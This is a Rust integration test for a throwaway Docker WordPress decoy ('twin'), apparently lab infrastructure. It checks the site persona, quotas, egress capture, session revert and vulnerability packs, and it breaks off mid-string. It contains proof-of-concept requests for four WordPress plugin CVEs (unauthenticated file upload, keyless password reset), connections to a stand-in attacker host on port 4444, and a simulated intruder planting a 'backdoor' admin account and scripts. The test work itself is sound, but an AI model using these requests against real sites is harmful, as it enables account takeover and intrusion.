//! The WordPress twin of `twins/wordpress` as the Docker driver runs it, from the kind spec
//! that ships with it: the site the persona describes, its values served as written and its
//! files dated as a site that installed them would date them, snapshot and revert between
//! sessions, traffic ending in a stand-in fake internet, quotas and health, the image holding
//! no secret, and each vuln pack's public check, positive with the pack on and negative with
//! it off.
//!
//! The checks are the least that shows each flaw, made against accounts of a twin that is
//! thrown away: a text file uploaded, a subscriber's password set or session obtained. None
//! writes or runs code in the twin.
//!
//! Skipped (with a `SKIPPED` line) unless Docker is available and `nginx:alpine`, the helper
//! image and the twin image are present:
//!
//! ```text
//! twins/wordpress/build.sh rsh-twin-wordpress:7.2
//! crates/rsh-twin/gateway/build.sh rsh-twin-gateway:latest
//! ```
//!
//! `RSH_TWIN_WORDPRESS_IMAGE` and `RSH_TWIN_HELPER_IMAGE` name other tags. A first start takes
//! tens of seconds. Every object is named `rsh-twin-…`, and a drop guard removes them.

use std::net::SocketAddr;
use std::path::PathBuf;
use std::process::Command;
use std::sync::Arc;
use std::time::Duration;

use rsh_base::{Env, SystemEnv, random_array};
use rsh_twin::driver::TwinDriver as _;
use rsh_twin::driver::docker::{DockerDriver, DockerDriverConfig};
use rsh_twin::{
    BackendSpec, ContainmentProbe, DestroyReason, DriverTimeouts, KindConfig, PoolConfig,
    RecordingObserver, StaticProbe, TwinEvent, TwinHealth, TwinKind, TwinLease, TwinPool,
};
use tokio::io::{AsyncReadExt, AsyncWriteExt};
use tokio::net::TcpStream;

const SITE: &str = "www.northwind-trading.example";
/// A grey PNG of 400 by 300 pixels, so that WordPress makes a thumbnail of it.
const PICTURE: &str = "iVBORw0KGgoAAAANSUhEUgAAAZAAAAEsCAIAAABi1XKVAAAC70lEQVR42u3UQREAAAzCMKQjHR3bJRL6aApwRCQADAvAsADDAjAsAMMCDAvAsAAMCzAsAMMCMCzAsAAMC8CwAMMCMCwAwwIMC8CwAAwLMCwAwwIwLMCwAAwLwLAAwwIwLMCwAAwLwLAAwwIwLADDAgwLwLAADAswLADDAjAswLAADAvAsADDAjAsAMMCDAvAsAAMCzAsAMMCMCzAsAAMC8CwAMMCMCzAsAAMC8CwAMMCMCwAwwIMC8CwAAwLMCwAwwIwLMCwAAwLwLAAwwIwLADDAgwLwLAADAswLADDAjAswLAADAvAsADDAjAswLAADAvAsADDAjAsAMMCDAvAsAAMCzAsAMMCMCzAsAAMC8CwAMMCMCwAwwIMC8CwAAwLMCwAwwIwLMCwAAwLwLAAwwIwLMCwAAwLwLAAwwIwLADDAgwLwLAADAswLADDAjAswLAADAvAsADDAjAsAMMCDAvAsAAMCzAsAMMCMCzAsAAMC8CwAMMCMCzAsAAMC8CwAMMCMCwAwwIMC8CwAAwLMCwAwwIwLMCwAAwLwLAAwwIwLADDAgwLwLAADAswLADDAjAswLAADAvAsADDAjAswLAADAvAsADDAjAsAMMCDAvAsAAMCzAsAMMCMCzAsAAMC8CwAMMCMCwAwwIMC8CwAAwLMCwAwwIwLMCwAAwLwLAAwwIwLMCwAAwLwLAAwwIwLADDAgwLwLAADAswLADDAjAswLAADAvAsADDAjAsAMMCDAvAsAAMCzAsAMMCMCzAsAAMC8CwAMMCMCzAsAAMC8CwAMMCMCwAwwIMC8CwAAwLMCwAwwIwLMCwAAwLwLAAwwIwLADDAgwLwLAADAswLADDAjAswLAADAswLAkAwwIwLMCwAAwLwLAAwwIwLADDAgwLwLAADAswLADDAjAswLAADAvAsADDAjAsAMMCDAvAsAAMCzAsAMMCMCzAsAAMCzAsAMMCMCzAsAAMC8CwAMMCMCwAwwIMC8CwAAwL+GziIEkyCMVXlgAAAABJRU5ErkJggg==";
const ALL_PACKS: &str = "CVE-2020-25213 CVE-2023-32243 CVE-2024-10924 CVE-2024-28000";

/// One container stack at a time.
static STACK: tokio::sync::Mutex<()> = tokio::sync::Mutex::const_new(());

fn docker(args: &[&str]) -> (bool, String) {
    match Command::new("docker").args(args).output() {
        Ok(o) => {
            let mut text = String::from_utf8_lossy(&o.stdout).into_owned();
            text.push_str(&String::from_utf8_lossy(&o.stderr));
            (o.status.success(), text.trim().to_owned())
        }
        Err(e) => (false, e.to_string()),
    }
}

fn run(args: &[&str]) -> String {
    let (ok, text) = docker(args);
    assert!(ok, "docker {args:?}: {text}");
    text
}

fn helper_image() -> String {
    std::env::var("RSH_TWIN_HELPER_IMAGE").unwrap_or_else(|_| "rsh-twin-gateway:latest".into())
}

fn twin_image() -> String {
    std::env::var("RSH_TWIN_WORDPRESS_IMAGE").unwrap_or_else(|_| "rsh-twin-wordpress:7.2".into())
}

fn available() -> bool {
    if !docker(&["version", "--format", "{{.Server.Version}}"]).0 {
        eprintln!("SKIPPED docker_wordpress: Docker is not available");
        return false;
    }
    for image in ["nginx:alpine".to_owned(), helper_image(), twin_image()] {
        if !docker(&["image", "inspect", &image]).0 {
            eprintln!("SKIPPED docker_wordpress: image {image} not present");
            return false;
        }
    }
    true
}

/// The kind of `twins/wordpress/kind.yaml`, with `packs` switched on.
fn wordpress_kind(packs: &str) -> KindConfig {
    let path = PathBuf::from(env!("CARGO_MANIFEST_DIR")).join("../../twins/wordpress/kind.yaml");
    let text = std::fs::read_to_string(&path).expect("kind.yaml");
    let mut kinds: Vec<KindConfig> = serde_yaml_ng::from_str(&text).expect("kind.yaml parses");
    let mut kind = kinds.pop().expect("one kind");
    assert!(kinds.is_empty());
    let BackendSpec::Docker(d) = &mut kind.spec.backend else {
        panic!("a docker kind")
    };
    d.image = twin_image();
    d.env.insert("SITE_VULNS".into(), packs.into());
    kind.warm = 1;
    kind.max_twins = 2;
    kind
}

/// Changes the site persona of the kind.
fn persona(kind: &mut KindConfig, change: impl FnOnce(&mut serde_json::Value)) {
    let BackendSpec::Docker(d) = &mut kind.spec.backend else {
        panic!("a docker kind")
    };
    let mut site = serde_json::from_str(&d.env["SITE"]).expect("SITE is JSON");
    change(&mut site);
    d.env.insert("SITE".into(), site.to_string());
}

/// The uplink network with a stand-in fake internet on it, and the clean-up of the run.
struct Lab {
    instance: String,
    third: u8,
}

impl Lab {
    fn new() -> Self {
        let env = SystemEnv::new();
        let r: [u8; 4] = random_array(&env as &dyn Env);
        Self {
            instance: format!(
                "wp{}",
                r.iter().map(|b| format!("{b:02x}")).collect::<String>()
            ),
            third: r[0],
        }
    }

    fn name(&self, what: &str) -> String {
        format!("rsh-twin-{}-{what}", self.instance)
    }

    /// An internal network with a TCP listener that answers with the PROXY header it was given,
    /// and a DNS server answering every name with 203.0.113.7.
    fn fake_internet(&self) -> Option<(String, SocketAddr, SocketAddr)> {
        let subnet = format!("10.232.{}.0/24", self.third);
        let tcp = format!("10.232.{}.10", self.third);
        let dns = format!("10.232.{}.11", self.third);
        let uplink = self.name("upl");
        let label = format!("rsh-twin.test={}", self.instance);
        let (ok, text) = docker(&[
            "network",
            "create",
            "--internal",
            "--label",
            &label,
            "--subnet",
            &subnet,
            &uplink,
        ]);
        if !ok {
            eprintln!("cannot create {uplink} ({subnet}): {text}");
            return None;
        }
        let script = "printf '%s' 'events {} stream { server { listen 9000 proxy_protocol; \
             return \"FAKE dst=$proxy_protocol_server_addr:$proxy_protocol_server_port\"; } }' \
             > /tmp/fake.conf && exec nginx -c /tmp/fake.conf -g 'daemon off;'";
        for (name, ip, image, script) in [
            (
                "fake-tcp",
                &tcp,
                "nginx:alpine".to_owned(),
                script.to_owned(),
            ),
            (
                "fake-dns",
                &dns,
                helper_image(),
                "exec dnsmasq -k --no-resolv --no-hosts --user=root --address=/#/203.0.113.7"
                    .to_owned(),
            ),
        ] {
            run(&[
                "run",
                "-d",
                "--ulimit",
                "core=1:1",
                "--name",
                &self.name(name),
                "--label",
                &label,
                "--network",
                &uplink,
                "--ip",
                ip,
                "--memory",
                "64m",
                "--entrypoint",
                "/bin/sh",
                &image,
                "-c",
                &script,
            ]);
        }
        Some((
            uplink,
            format!("{tcp}:9000").parse().expect("address"),
            format!("{dns}:53").parse().expect("address"),
        ))
    }

    fn driver(&self) -> Option<Arc<DockerDriver>> {
        let (uplink, upstream, dns) = self.fake_internet()?;
        let mut c = DockerDriverConfig::new(&self.instance);
        c.name_prefix = "rsh-twin-".into();
        c.helper_image = helper_image();
        c.gateway = Some(
            serde_json::from_value(serde_json::json!({
                "upstream": upstream,
                "dns_upstream": dns,
                "uplink_network": uplink,
            }))
            .expect("gateway config"),
        );
        Some(Arc::new(DockerDriver::new(c).expect("driver")))
    }
}

impl Drop for Lab {
    fn drop(&mut self) {
        for filter in [
            format!("label=rsh-twin.instance={}", self.instance),
            format!("label=rsh-twin.test={}", self.instance),
        ] {
            for id in docker(&["ps", "-aq", "--filter", &filter]).1.lines() {
                let _ = docker(&["rm", "-f", "-v", id]);
            }
        }
        for filter in [
            format!("label=rsh-twin.instance={}", self.instance),
            format!("label=rsh-twin.test={}", self.instance),
        ] {
            for id in docker(&["network", "ls", "-q", "--filter", &filter])
                .1
                .lines()
            {
                let _ = docker(&["network", "rm", id]);
            }
        }
    }
}

fn pool(driver: Arc<DockerDriver>, kind: KindConfig, obs: Arc<RecordingObserver>) -> TwinPool {
    TwinPool::new(
        PoolConfig {
            kinds: vec![kind],
            max_total_twins: 2,
            probe_max_age_ms: 600_000,
            probe_timeout_ms: 5_000,
            allow_without_probes: false,
            destroy_attempts: 3,
            timeouts: DriverTimeouts {
                ready_ms: 240_000,
                ..DriverTimeouts::default()
            },
            quotas: Default::default(),
            replenish_parallelism: 1,
            state_file: None,
        },
        driver,
        Arc::new(SystemEnv::new()),
        obs,
        vec![Arc::new(StaticProbe::healthy("test")) as Arc<dyn ContainmentProbe>],
    )
    .expect("pool")
}

fn wordpress() -> TwinKind {
    TwinKind::new("wordpress").expect("kind")
}

// --- a small HTTP client, over the lease's endpoint ----------------------------------------

struct Answer {
    status: u16,
    headers: Vec<(String, String)>,
    body: String,
}

impl Answer {
    fn header(&self, name: &str) -> Option<&str> {
        self.headers
            .iter()
            .find(|(k, _)| k.eq_ignore_ascii_case(name))
            .map(|(_, v)| v.as_str())
    }

    /// `name=value` of every cookie set, for a `Cookie` header.
    fn cookies(&self) -> String {
        self.headers
            .iter()
            .filter(|(k, _)| k.eq_ignore_ascii_case("set-cookie"))
            .filter_map(|(_, v)| v.split(';').next())
            .collect::<Vec<_>>()
            .join("; ")
    }

    fn logged_in(&self) -> bool {
        self.cookies().contains("wordpress_logged_in_")
    }
}

/// One HTTP/1.0 exchange with the site, whose answer ends with the connection.
async fn request(
    addr: SocketAddr,
    method: &str,
    path: &str,
    headers: &[(&str, &str)],
    body: &[u8],
) -> Answer {
    let mut head = format!(
        "{method} {path} HTTP/1.0\r\nHost: {SITE}\r\nContent-Length: {}\r\n",
        body.len()
    );
    for (k, v) in headers {
        head.push_str(&format!("{k}: {v}\r\n"));
    }
    head.push_str("\r\n");
    let mut raw = Vec::new();
    let exchange = async {
        let mut c = TcpStream::connect(addr).await.expect("connect");
        c.write_all(head.as_bytes()).await.expect("send");
        c.write_all(body).await.expect("send");
        let _ = c.read_to_end(&mut raw).await;
    };
    tokio::time::timeout(Duration::from_secs(90), exchange)
        .await
        .unwrap_or_else(|_| panic!("{method} {path}: no answer"));
    let text = String::from_utf8_lossy(&raw);
    let (head, body) = text.split_once("\r\n\r\n").unwrap_or((&text, ""));
    let mut lines = head.lines();
    let status = lines
        .next()
        .and_then(|l| l.split_whitespace().nth(1))
        .and_then(|s| s.parse().ok())
        .unwrap_or_else(|| panic!("{method} {path}: {text}"));
    Answer {
        status,
        headers: lines
            .filter_map(|l| l.split_once(": "))
            .map(|(k, v)| (k.to_owned(), v.to_owned()))
            .collect(),
        body: body.to_owned(),
    }
}

async fn get(addr: SocketAddr, path: &str) -> Answer {
    request(addr, "GET", path, &[], b"").await
}

/// The `Last-Modified` of the file at `path`.
async fn modified(addr: SocketAddr, path: &str) -> String {
    let answer = get(addr, path).await;
    assert_eq!(answer.status, 200, "{path}");
    answer
        .header("last-modified")
        .unwrap_or_else(|| panic!("{path}: no Last-Modified"))
        .to_owned()
}

/// Each release file of the persona's site is dated `update_delay_days` (3) after the release
/// appeared, give or take half a day, never at the date of the installation in 2019 and never
/// at the start of the twin. The release is the newest entry of the pinned archive (UTC):
/// `unzip -l` of the files of plugins.lock and artifacts.lock.
async fn release_dates(addr: SocketAddr, files: &[(&str, &[&str])]) -> Vec<String> {
    let mut found = Vec::new();
    for (path, days) in files {
        let date = modified(addr, &format!("/wp-content/{path}")).await;
        assert!(days.iter().any(|d| date.contains(d)), "{path}: {date}");
        found.push(date);
    }
    found
}

/// Releases 2026-12-14, 2026-11-23, 2026-05-28 and 2026-12-08.
const STOCK_DATES: &[(&str, &[&str])] = &[
    ("plugins/wordpress-seo/readme.txt", &["17 Dec 2026"]),
    ("plugins/contact-form-7/readme.txt", &["26 Nov 2026"]),
    ("plugins/classic-editor/readme.txt", &["31 May 2026"]),
    ("themes/astra/style.css", &["11 Dec 2026"]),
];

/// Releases 2020-05-14, 2023-05-28, 2023-04-17, 2024-11-05 and 2024-07-29.
const PACK_DATES: &[(&str, &[&str])] = &[
    ("plugins/wp-file-manager/readme.txt", &["17 May 2020"]),
    (
        "plugins/elementor/readme.txt",
        &["31 May 2023", "01 Jun 2023"],
    ),
    (
        "plugins/essential-addons-for-elementor-lite/readme.txt",
        &["20 Apr 2023"],
    ),
    ("plugins/really-simple-ssl/readme.txt", &["08 Nov 2024"]),
    (
        "plugins/litespeed-cache/readme.txt",
        &["01 Aug 2024", "02 Aug 2024"],
    ),
];

/// `(guid, source_url)` of every media item the REST API shows anybody.
async fn media(addr: SocketAddr) -> Vec<(String, String)> {
    let answer = get(addr, "/?rest_route=/wp/v2/media").await;
    assert_eq!(answer.status, 200, "{}", answer.body);
    let items: Vec<serde_json::Value> = serde_json::from_str(&answer.body).expect("JSON");
    items
        .iter()
        .map(|m| {
            let text = |v: &serde_json::Value| v.as_str().expect("a string").to_owned();
            (text(&m["guid"]["rendered"]), text(&m["source_url"]))
        })
        .collect()
}

async fn login(addr: SocketAddr, user: &str, password: &str) -> Answer {
    let encode = |s: &str| {
        s.bytes()
            .map(|b| {
                if b.is_ascii_alphanumeric() {
                    (b as char).to_string()
                } else {
                    format!("%{b:02X}")
                }
            })
            .collect::<String>()
    };
    let form = format!(
        "log={}&pwd={}&testcookie=1&wp-submit=Log+In",
        encode(user),
        encode(password)
    );
    request(
        addr,
        "POST",
        "/wp-login.php",
        &[
            ("Content-Type", "application/x-www-form-urlencoded"),
            ("Cookie", "wordpress_test_cookie=WP+Cookie+check"),
        ],
        form.as_bytes(),
    )
    .await
}

// --- inside the twin, as an intruder with code execution would -----------------------------

/// PHP run by the web server's user with WordPress loaded.
fn php(twin: &str, code: &str) -> String {
    let code = format!(
        "$_SERVER['HTTP_HOST']='{SITE}'; require '/var/www/html/wp-load.php'; \
         require_once ABSPATH.'wp-admin/includes/admin.php'; {code}"
    );
    run(&["exec", "-u", "www-data", twin, "php", "-r", &code])
}

fn sql(twin: &str, query: &str) -> String {
    run(&[
        "exec",
        twin,
        "mariadb",
        "wordpress",
        "-N",
        "--raw",
        "-e",
        query,
    ])
}

fn sh(twin: &str, script: &str) -> (bool, String) {
    docker(&["exec", "-u", "www-data", twin, "/bin/sh", "-c", script])
}

/// What a freshly seeded site holds: the things the next test of a twin changes.
fn site_state(twin: &str) -> String {
    let users = sql(twin, "SELECT user_login FROM wp_users ORDER BY ID");
    let active = sql(
        twin,
        "SELECT option_value FROM wp_options WHERE option_name='active_plugins'",
    );
    let files = sh(
        twin,
        "cd /var/www/html/wp-content && ls -1 plugins uploads/2023/03 && \
         sha256sum plugins/classic-editor/classic-editor.php; ls -A /tmp /var/tmp",
    )
    .1;
    format!("{users}\n{active}\n{files}")
}

fn endpoint(lease: &TwinLease) -> SocketAddr {
    lease.endpoint("http").expect("http endpoint")
}

async fn until(what: &str, seconds: u64, mut ready: impl FnMut() -> bool) {
    tokio::time::timeout(Duration::from_secs(seconds), async {
        while !ready() {
            tokio::time::sleep(Duration::from_millis(200)).await;
        }
    })
    .await
    .unwrap_or_else(|_| panic!("timed out waiting until {what}"));
}

fn health_failures(obs: &RecordingObserver) -> usize {
    obs.events()
        .iter()
        .filter(|r| matches!(r.event, TwinEvent::HealthFailure { .. }))
        .count()
}

#[tokio::test(flavor = "multi_thread", worker_threads = 2)]
async fn a_wordpress_twin_serves_its_site_and_leaves_nothing_behind() {
    if !available() {
        return;
    }
    let _one = STACK.lock().await;
    let lab = Lab::new();
    let Some(driver) = lab.driver() else {
        eprintln!("SKIPPED docker_wordpress: the uplink subnet is taken");
        return;
    };
    let obs = Arc::new(RecordingObserver::default());
    let twins = pool(driver.clone(), wordpress_kind(""), obs.clone());
    let report = twins.maintain().await;
    assert_eq!(report.created, 1, "{:#?}", obs.events());
    let lease = twins.acquire(&wordpress(), "s1").await.expect("lease");
    let addr = endpoint(&lease);
    let twin = driver.objects(lease.twin_id()).twin_container;

    // The site of the persona, as a visitor sees it.
    let home = get(addr, "/").await;
    assert_eq!(home.status, 200);
    assert!(home.body.contains("Northwind Trading"), "{}", home.body);
    assert!(
        home.body
            .contains(r#"<meta name="generator" content="WordPress 7.2" />"#),
        "generator"
    );
    assert!(home.body.contains("Sencha from Shizuoka"));
    assert_eq!(home.header("server"), Some("Apache/2.4.71 (Debian)"));
    let author = get(addr, "/?author=2").await;
    assert_eq!(
        author.header("location"),
        Some(format!("https://{SITE}/author/jsmith/").as_str())
    );
    let users = get(addr, "/?rest_route=/wp/v2/users").await;
    for name in ["jsmith", "mlopez", "dpatel"] {
        assert!(users.body.contains(name), "{}", users.body);
    }
    // An upload of the persona is served, with its date.
    let list = get(addr, "/wp-content/uploads/2023/03/spring-price-list.csv").await;
    assert_eq!(list.status, 200);
    assert!(list.body.contains("Arabica Supremo"), "{}", list.body);
    let form = get(addr, "/contact/").await;
    assert!(form.body.contains("wpcf7-form"), "contact form");

    // The times the web server shows: of releases, of uploads and of their directories.
    let dates = release_dates(addr, STOCK_DATES).await;
    assert_eq!(
        list.header("last-modified"),
        Some("Tue, 14 Mar 2023 08:40:00 GMT")
    );
    let uploads = get(addr, "/wp-content/uploads/").await;
    assert!(
        uploads.body.contains("2023-03-14 08:40"),
        "{}",
        uploads.body
    );
    // An upload's GUID is its address, as after an upload through WordPress.
    let url = format!("https://{SITE}/wp-content/uploads/2023/03/spring-price-list.csv");
    assert_eq!(media(addr).await, [(url.clone(), url)]);

    // What the README of the lab reference records of the same versions.
    let methods = request(
        addr,
        "POST",
        "/xmlrpc.php",
        &[("Content-Type", "text/xml")],
        b"<?xml version=\"1.0\"?><methodCall><methodName>system.listMethods</methodName></methodCall>",
    )
    .await;
    assert_eq!(methods.status, 200);
    assert_eq!(
        methods.body.matches("<string>").count(),
        80,
        "{}",
        methods.body
    );
    let ajax = get(addr, "/wp-admin/admin-ajax.php").await;
    assert_eq!((ajax.status, ajax.body.as_str()), (400, "0"));
    assert_eq!(get(addr, "/wp-admin/setup-config.php").await.status, 409);
    assert_eq!(get(addr, "/wp-settings.php").await.status, 500);
    let listing = get(addr, "/wp-content/uploads/").await;
    assert!(
        listing.body.contains("Index of /wp-content/uploads"),
        "{}",
        listing.body
    );

    // The honey passwords open the site; others do not.
    assert!(
        login(addr, "nwt_admin", "Northwind-WP-2026!")
            .await
            .logged_in()
    );
    assert!(login(addr, "mlopez", "Welcome123").await.logged_in());
    assert!(!login(addr, "nwt_admin", "wrong").await.logged_in());
    let plugins = {
        let admin = login(addr, "nwt_admin", "Northwind-WP-2026!").await;
        let cookie = admin.cookies();
        request(
            addr,
            "GET",
            "/wp-admin/plugins.php",
            &[("Cookie", &cookie)],
            b"",
        )
        .await
    };
    assert_eq!(plugins.status, 200);
    assert!(plugins.body.contains("wp-seo.php"), "plugins page");
    assert!(!plugins.body.contains("wp-file-manager"), "no vuln pack");

    // With every pack off, every public check is negative.
    let fm = get(
        addr,
        "/wp-content/plugins/wp-file-manager/lib/php/connector.minimal.php",
    )
    .await;
    assert_eq!(fm.status, 404, "CVE-2020-25213 off");
    let eael = request(
        addr,
        "POST",
        "/wp-admin/admin-ajax.php",
        &[("Content-Type", "application/x-www-form-urlencoded")],
        b"eael-resetpassword-submit=1&page_id=1&widget_id=1&rp_login=newsletter",
    )
    .await;
    assert_eq!(
        (eael.status, eael.body.as_str()),
        (400, "0"),
        "CVE-2023-32243 off"
    );
    let rss = request(
        addr,
        "POST",
        "/?rest_route=/reallysimplessl/v1/two_fa/skip_onboarding",
        &[("Content-Type", "application/json")],
        br#"{"user_id":6,"login_nonce":"nope","redirect_to":"/"}"#,
    )
    .await;
    assert_eq!(rss.status, 404, "CVE-2024-10924 off: {}", rss.body);
    let me = request(
        addr,
        "GET",
        "/?rest_route=/wp/v2/users/me",
        &[("Cookie", "litespeed_role=1; litespeed_hash=abcdef")],
        b"",
    )
    .await;
    assert_eq!(me.status, 401, "CVE-2024-28000 off");
    assert!(get(addr, "/trade-account/").await.status == 404);

    // The health endpoint is on the twin's loopback only, and no packs means no other port.
    assert!(docker(&["exec", &twin, "/usr/local/sbin/site-health"]).0);
    let ports = run(&[
        "inspect",
        "--format",
        "{{json .NetworkSettings.Ports}}",
        &twin,
    ]);
    assert!(ports == "{}" || ports == "null", "{ports}");

    // Quotas as the kind asks: processors, memory without swap, processes, root read-only.
    let limits = run(&[
        "inspect",
        "--format",
        "{{.HostConfig.NanoCpus}} {{.HostConfig.Memory}} {{.HostConfig.MemorySwap}} \
         {{.HostConfig.PidsLimit}} {{.HostConfig.ReadonlyRootfs}} {{.HostConfig.LogConfig.Type}}",
        &twin,
    ]);
    assert_eq!(limits, "2000000000 1073741824 1073741824 256 true none");
    // The same as the control groups hold them (version 2, else version 1).
    let cgroup = run(&[
        "exec",
        &twin,
        "/bin/sh",
        "-c",
        "cd /sys/fs/cgroup; if [ -f memory.max ]; then cat memory.max pids.max; \
         else cat memory/memory.limit_in_bytes pids/pids.max; fi",
    ]);
    assert_eq!(cgroup, "1073741824\n256");
    let (written, full) = sh(
        &twin,
        "dd if=/dev/zero of=/var/tmp/fill bs=1M count=32 2>&1",
    );
    assert!(!written && full.contains("No space left"), "{full}");
    let _ = sh(&twin, "rm -f /var/tmp/fill");
    let (written, refused) = sh(&twin, "touch /usr/local/bin/x /etc/x 2>&1");
    assert!(
        !written && refused.contains("Read-only file system"),
        "{refused}"
    );
    // What the image keeps for itself and the start script's environment stay out of reach.
    let (_, denied) = sh(
        &twin,
        "ls /usr/share/wordpress-dist 2>&1; cat /proc/1/environ 2>&1",
    );
    assert_eq!(denied.matches("Permission denied").count(), 2, "{denied}");

    // Outbound traffic ends in the fake internet: any name, any address.
    let out = php(
        &twin,
        "foreach (['198.51.100.77', 'updates.attacker.example'] as $h) { \
           $f = @fsockopen($h, $h === '198.51.100.77' ? 4444 : 80, $e, $s, 10); \
           echo $f ? fread($f, 200) : \"no $h: $s\", \"\\n\"; } \
         echo gethostbyname('updates.attacker.example');",
    );
    assert_eq!(
        out,
        "FAKE dst=198.51.100.77:4444\nFAKE dst=203.0.113.7:80\n203.0.113.7"
    );

    // What an intruder changes during a session ...
    let fresh = site_state(&twin);
    php(
        &twin,
        "wp_insert_user(['user_login'=>'backdoor','user_pass'=>'Check-1x','role'=>'administrator', \
         'user_email'=>'backdoor@example.net']); \
         file_put_contents(ABSPATH.'wp-content/uploads/2023/03/dropped.txt', 'dropped'); \
         file_put_contents(ABSPATH.'wp-content/plugins/classic-editor/classic-editor.php', \"\\n// changed\\n\", FILE_APPEND); \
         mkdir(ABSPATH.'wp-content/plugins/added'); \
         file_put_contents(ABSPATH.'wp-content/plugins/added/added.php', \"<?php\\n/* Plugin Name: Added */\\n\"); \
         deactivate_plugins('wordpress-seo/wp-seo.php'); \
         foreach (['/tmp', '/var/tmp', ABSPATH.'wp-content/uploads'] as $d) { \
           file_put_contents(\"$d/stage.sh\", \"#!/bin/sh\\necho ran\\n\"); chmod(\"$d/stage.sh\", 0755); }",
    );
    // (The temporary directories and the document root run programs, as an ordinary
    // server's do.)
    for path in [
        "/tmp/stage.sh",
        "/var/tmp/stage.sh",
        "/var/www/html/wp-content/uploads/stage.sh",
    ] {
        assert_eq!(sh(&twin, path), (true, "ran".to_owned()), "{path}");
    }
    let changed = site_state(&twin);
    assert_ne!(changed, fresh);
    assert!(changed.contains("backdoor") && changed.contains("dropped.txt"));

    // ... is gone with the session: the twin is destroyed, not repaired.
    let gone = lease.twin_id().clone();
    let old = driver.objects(&gone);
    assert_eq!(
        twins.end_session("s1", DestroyReason::SessionEnded).await,
        1
    );
    assert!(!docker(&["inspect", &old.twin_container]).0);
    assert!(!docker(&["network", "inspect", &old.twin_network]).0);
    assert_eq!(twins.maintain().await.created, 1, "{:#?}", obs.events());
    let next = twins.acquire(&wordpress(), "s2").await.expect("lease");
    assert_ne!(next.twin_id(), &gone);
    let second = driver.objects(next.twin_id()).twin_container;
    assert_eq!(site_state(&second), fresh);
    // Another twin of the same site shows the same files at the same times.
    assert_eq!(release_dates(endpoint(&next), STOCK_DATES).await, dates);
    assert!(
        !login(endpoint(&next), "backdoor", "Check-1x")
            .await
            .logged_in()
    );

    // Health: whole and serving.
    assert_eq!(
        driver.health(next.twin_id()).await.expect("health"),
        TwinHealth::Healthy
    );
    // An intruder who breaks the application keeps their twin: only the image's first verdict
    // counts.
    sql(
        &second,
        "DELETE FROM wp_options WHERE option_name='siteurl'",
    );
    until("the image's check fails", 60, || {
        docker(&["inspect", "--format", "{{.State.Health.Status}}", &second]).1 == "unhealthy"
    })
    .await;
    assert_eq!(
        driver.health(next.twin_id()).await.expect("health"),
        TwinHealth::Healthy
    );

    // A dead egress agent is noticed at once, without a health check.
    let agent = driver.objects(next.twin_id()).egress_container;
    let revoked = next.revoked();
    let failures = health_failures(&obs);
    run(&["kill", &agent]);
    tokio::time::timeout(Duration::from_secs(10), revoked.cancelled())
        .await
        .expect("the lease is revoked when the agent dies");
    until("the twin is removed", 60, || {
        !docker(&["inspect", &second]).0
    })
    .await;
    assert_eq!(health_failures(&obs), failures + 1);

    // So is the death of the web server inside the twin.
    assert_eq!(twins.maintain().await.created, 1, "{:#?}", obs.events());
    let third = twins.acquire(&wordpress(), "s3").await.expect("lease");
    let container = driver.objects(third.twin_id()).twin_container;
    let revoked = third.revoked();
    let _ = docker(&[
        "exec",
        &container,
        "/bin/sh",
        "-c",
        "kill $(cat /var/run/apache2/apache2.pid)",
    ]);
    tokio::time::timeout(Duration::from_secs(30), revoked.cancelled())
        .await
        .expect("the lease is revoked when the web server dies");

    twins.shutdown().await;
    let filter = format!("label=rsh-twin.instance={}", lab.instance);
    assert_eq!(docker(&["ps", "-aq", "--filter", &filter]).1, "");
    assert_eq!(docker(&["network", "ls", "-q", "--filter", &filter]).1, "");
}

#[tokio::test(flavor = "multi_thread", worker_threads = 2)]
async fn each_vuln_pack_is_positive_when_on() {
    if !available() {
        return;
    }
    let _one = STACK.lock().await;
    let lab = Lab::new();
    let Some(driver) = lab.driver() else {
        eprintln!("SKIPPED docker_wordpress: the uplink subnet is taken");
        return;
    };
    let obs = Arc::new(RecordingObserver::default());
    let twins = pool(driver.clone(), wordpress_kind(ALL_PACKS), obs.clone());
    assert_eq!(twins.maintain().await.created, 1, "{:#?}", obs.events());
    let lease = twins.acquire(&wordpress(), "s1").await.expect("lease");
    let addr = endpoint(&lease);
    let twin = driver.objects(lease.twin_id()).twin_container;
    release_dates(addr, STOCK_DATES).await;
    release_dates(addr, PACK_DATES).await;
    let subscriber = sql(
        &twin,
        "SELECT ID FROM wp_users WHERE user_login='newsletter'",
    );

    // CVE-2020-25213, File Manager before 6.9 (https://nvd.nist.gov/vuln/detail/CVE-2020-25213):
    // the elFinder connector takes an upload from anybody. A text file is enough to see it.
    let boundary = "rshcheckboundary";
    let multipart = format!(
        "--{boundary}\r\nContent-Disposition: form-data; name=\"cmd\"\r\n\r\nupload\r\n\
         --{boundary}\r\nContent-Disposition: form-data; name=\"target\"\r\n\r\nl1_Lw\r\n\
         --{boundary}\r\nContent-Disposition: form-data; name=\"upload[]\"; filename=\"check.txt\"\r\n\
         Content-Type: text/plain\r\n\r\nrsh-check\r\n--{boundary}--\r\n"
    );
    let content_type = format!("multipart/form-data; boundary={boundary}");
    let connector = "/wp-content/plugins/wp-file-manager/lib/php/connector.minimal.php";
    let upload = request(
        addr,
        "POST",
        connector,
        &[("Content-Type", &content_type)],
        multipart.as_bytes(),
    )
    .await;
    assert_eq!(upload.status, 200, "{}", upload.body);
    assert!(upload.body.contains("\"added\""), "{}", upload.body);
    let back = get(
        addr,
        "/wp-content/plugins/wp-file-manager/lib/files/check.txt",
    )
    .await;
    assert_eq!((back.status, back.body.as_str()), (200, "rsh-check"));

    // CVE-2023-32243, Essential Addons for Elementor 5.4.0 to 5.7.1
    // (https://nvd.nist.gov/vuln/detail/CVE-2023-32243): the reset form sets a password with
    // no reset key. The page a visitor gets carries the only token asked for.
    let page = get(addr, "/trade-account/").await;
    assert_eq!(page.status, 200);
    let nonce = page
        .body
        .split_once("var localize = {")
        .and_then(|(_, rest)| rest.split_once("\"nonce\":\""))
        .and_then(|(_, rest)| rest.split_once('"'))
        .map(|(value, _)| value.to_owned())
        .expect("the public token");
    let id_of = |name: &str| {
        let (_, rest) = page.body.split_once(&format!("name=\"{name}\""))?;
        let (_, rest) = rest.split_once("value=\"")?;
        rest.split_once('"').map(|(v, _)| v.to_owned())
    };
    let (page_id, widget_id) = (
        id_of("page_id").expect("page id"),
        id_of("widget_id").expect("widget id"),
    );
    assert!(
        login(addr, "newsletter", "newsletter-2022")
            .await
            .logged_in()
    );
    let form = format!(
        "eael-resetpassword-submit=1&page_id={page_id}&widget_id={widget_id}\
